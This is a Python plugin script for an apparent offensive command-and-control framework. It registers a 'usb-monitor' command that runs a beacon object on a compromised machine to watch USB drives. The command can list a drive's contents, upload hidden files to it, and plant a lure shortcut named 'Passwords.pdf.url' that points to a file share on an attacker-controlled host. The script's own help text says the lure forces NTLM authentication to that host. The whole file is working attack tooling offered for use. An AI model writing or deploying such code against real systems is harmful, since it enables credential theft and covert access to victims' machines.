import conquest
import os.path
import re
import struct

ASYNC_DLL = conquest.resources_root() + "/async-bof-loader/dist/async-bof.dll"
EXPORT_FUNC = "Run"
SCRIPT_DIR = os.path.dirname(__file__)

if not os.path.exists(ASYNC_DLL):
    raise FileNotFoundError(f"Async BOF DLL not found: {ASYNC_DLL}")

# Action type bitmask (list & put can be used simultaneously)
ACTION_NONE = 0         # 0x00
ACTION_LIST = 1 << 0    # 0x01 
ACTION_PUT = 1 << 1     # 0x02

def create_url(host):
    return (
        "[InternetShortcut]\r\n"
        f"URL=file://{host}/share\r\n"
        "IconFile=C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe\r\n"
        "IconIndex=11\r\n"
    ).encode('utf-8')

def _usbMonitor(agentId, cmdline, args):
    list_files = conquest.get_bool(args, 0)
    put_file_path = conquest.get_string(args, 1)
    coerce = conquest.get_bool(args, 2)
    target = conquest.get_string(args, 3)
    name = conquest.get_string(args, 4)
    hidden = conquest.get_bool(args, 5)

    action = ACTION_NONE
    file_contents = b""
    file_name = ""

    # Directory listing
    if list_files:
        action |= ACTION_LIST

    # File upload
    if put_file_path:
        try:
            with open(put_file_path, 'rb') as f:
                file_contents = f.read()
        except Exception as e:
            conquest.error(agentId, f"Failed to read file: {e}", cmdline)
            return
        action |= ACTION_PUT
        file_name = name if name else os.path.basename(put_file_path)

    # Coercion
    elif coerce:
        if not target:
            conquest.error(agentId, "Missing required flag: --target", cmdline)
            return

        action |= ACTION_PUT
        file_contents = create_url(target)
        file_name = name if name else "Passwords.pdf.url"
        
    bof = os.path.join(SCRIPT_DIR, "usb-monitor.x64.o")
    params = conquest.bof_pack("izbi", [
        action,
        file_name,
        file_contents,
        int(hidden),
    ])

    if os.path.exists(bof):
        conquest.execute_alias(agentId, cmdline, f"dll {ASYNC_DLL} {EXPORT_FUNC} {conquest.async_bof_pack(bof, params)}")
    else:
        conquest.error(agentId, f"Failed to open object file: {bof}", cmdline)

cmd_usbMonitor = (
    conquest.createCommand(name="usb-monitor", description="Notify when a USB device is connected/disconnected (async).", example="usb-monitor",
                           message="Tasked agent to notify when a USB device is connected or disconnected.", mitre=["T1120"])
            .addFlagBool("--list", "list-files", "List files and directories on the connected USB drive.")
            .addFlagString("--put", "file", "Path to the file to upload to the connected USB drive.")
            .addFlagBool("--coerce", "coerce", "Upload a malicious .url file to force NTLM authentication to an attacker-controlled system (requires user interaction).\nRequires --target.")
            .addFlagString("--target", "target", "Hostname or IP address of attacker-controlled system for coercion.")
            .addFlagString("--name", "name", "Name of the uploaded file.")
            .addFlagBool("--hidden", "hidden", "Hide the uploaded file on the USB drive.")
            .setHandler(_usbMonitor)
).registerToGroup("situational awareness")

